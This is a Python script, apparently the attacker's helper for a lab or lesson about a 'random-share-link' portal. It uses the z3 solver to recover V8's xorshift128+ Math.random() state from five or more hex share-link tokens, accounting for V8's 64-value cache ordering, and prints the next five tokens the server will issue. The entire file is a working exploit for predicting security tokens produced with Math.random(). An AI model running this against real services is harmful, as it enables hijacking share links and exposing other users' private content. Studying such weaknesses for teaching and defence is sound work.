#!/usr/bin/python3 -I
"""Predict V8's Math.random() from a few of its outputs (the attacker's helper for random-share-link).

    v8-random.py <hex-token> <hex-token> ...

Each token is Math.random().toString(16).slice(2), in the order the server issued them, one
Math.random() per token with nothing else drawn in between (the portal's share links). A Math.random()
is (state0 >> 11) / 2**53 of V8's xorshift128+ generator, so a token shows the top 53 bits of state0.
The script solves the generator's 128-bit state with the z3 theorem prover and prints the next 5
tokens in the same format, or `no state found`. It needs at least 5 tokens.

How V8 hands the numbers out (v8/src/numbers/math-random.cc): it fills a cache of 64 values by running
xorshift128+ 64 times, then returns the cache from its LAST entry to its first, so within each block of
64 the values are issued in the reverse of the order they were generated. So 5 tokens in a row are 4
consecutive outputs read backwards: z3 solves them for the state, and the rest of the stream (forwards
and backwards; both steps are cheap on integers) says where the block borders fall: the script tries
every border position and keeps those under which all the tokens match. With too few tokens to span a
refill the border cannot be told, and the script prefers a position where the next 5 tokens come from
the same block (the lesson's first prediction is the next token).

A token that cannot be Math.random().toString(16).slice(2) at all (more than 14 digits, upper case,
base64url) has no state to find either: the script says `no state found` for it, before z3 runs.
"""

import sys

z3 = None


def load_z3():
    global z3
    try:
        import z3 as solver_module
    except ImportError:  # pragma: no cover
        sys.exit("v8-random.py: python3-z3 is not installed")
    z3 = solver_module

MASK = (1 << 64) - 1
CACHE = 64
PREDICT = 5
WINDOW = 5
MIN_TOKENS = 5
MAX_WINDOWS = 8  # z3 runs on at most this many starting positions: the worst case is bounded


def step_int(s0, s1):
    """One xorshift128+ step as V8 runs it, on integers: the new (state0, state1)."""
    a = (s0 ^ (s0 << 23)) & MASK
    a ^= a >> 17
    a ^= s1
    a ^= s1 >> 26
    return s1, a


def unstep_int(s0, s1):
    """The inverse of step_int: the (state0, state1) it came from."""
    t = s1 ^ s0 ^ (s0 >> 26)  # t = u ^ (u >> 17), where u = a ^ (a << 23)
    u = t ^ (t >> 17) ^ (t >> 34) ^ (t >> 51)
    a = (u ^ (u << 23) ^ (u << 46)) & MASK
    return a, s0


def step_sym(s0, s1):
    """The same step on z3 bit-vectors."""
    a = s0 ^ (s0 << 23)
    a = a ^ z3.LShR(a, 17)
    a = a ^ s1
    a = a ^ z3.LShR(s1, 26)
    return s1, a


def parse(token):
    """The 53 bits a token shows, or None when it is not a Math.random().toString(16).slice(2) value."""
    if not token or len(token) > 14 or any(c not in "0123456789abcdef" for c in token):
        return None
    # 53 bits are 13.25 hex digits: the 14th digit is 0 or 8, and toString drops a trailing zero.
    return int(token.ljust(14, "0"), 16) >> 3


def fmt(state0):
    """toString(16).slice(2) of the number state0 stands for: 14 hex digits, trailing zeros dropped."""
    return ("%014x" % ((state0 >> 11) << 3)).rstrip("0") or "0"


def solve_window(values):
    """The state before the first of `values` (consecutive outputs, oldest first), or None."""
    s0, s1 = z3.BitVecs("s0 s1", 64)
    solver = z3.Solver()
    solver.set("timeout", 10000)
    a, b = s0, s1
    for v in values:
        a, b = step_sym(a, b)
        solver.add(z3.Extract(63, 11, a) == v)
    if solver.check() != z3.sat:
        return None
    m = solver.model()
    return m.eval(s0, model_completion=True).as_long(), m.eval(s1, model_completion=True).as_long()


def stream(state, low, high):
    """{index: state0 of output `index`}; index 0 is the first output after `state`, negative indexes
    are the outputs before it."""
    out = {}
    s0, s1 = state
    for k in range(0, high + 1):
        s0, s1 = step_int(s0, s1)
        out[k] = s0
    s0, s1 = state
    for k in range(-1, low - 1, -1):
        out[k] = s0  # the state0 the next output was made from is the previous output
        s0, s1 = unstep_int(s0, s1)
    return out


def next_index(k, border):
    """The output index of the value issued after the one at index k, when blocks start at indexes
    that are `border` mod 64: inside a block the value before; after a block's first output, the last
    output of the next block."""
    return k + 2 * CACHE - 1 if k % CACHE == border else k - 1


def prev_index(k, border):
    """The inverse of next_index."""
    return k - (2 * CACHE - 1) if k % CACHE == (border - 1) % CACHE else k + 1


def main(argv):
    if len(argv) < MIN_TOKENS:
        sys.exit("usage: v8-random.py <hex-token> ... (at least %d, in the order issued)" % MIN_TOKENS)
    values = [parse(t) for t in argv]
    if None in values:
        print("no state found")
        return 1
    load_z3()
    n = len(values)
    for i in range(min(n - WINDOW + 1, MAX_WINDOWS)):
        # Value i + WINDOW - 1 is the first output after the state, value i the WINDOW-th.
        state = solve_window(values[i:i + WINDOW][::-1])
        if state is None:
            continue
        best = None
        for border in range(CACHE):
            idx = {i: WINDOW - 1}
            for j in range(i - 1, -1, -1):
                idx[j] = prev_index(idx[j + 1], border)
            for j in range(i + 1, n + PREDICT):
                idx[j] = next_index(idx[j - 1], border)
            gens = stream(state, min(idx.values()) - 1, max(idx.values()) + 1)
            if all(gens[idx[j]] >> 11 == values[j] for j in range(n)):
                jumps = sum(1 for j in range(n, n + PREDICT) if idx[j] != idx[j - 1] - 1)
                if best is None or jumps < best[0]:
                    best = (jumps, [fmt(gens[idx[j]]) for j in range(n, n + PREDICT)])
        if best:
            print("\n".join(best[1]))
            return 0
    print("no state found")
    return 1


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
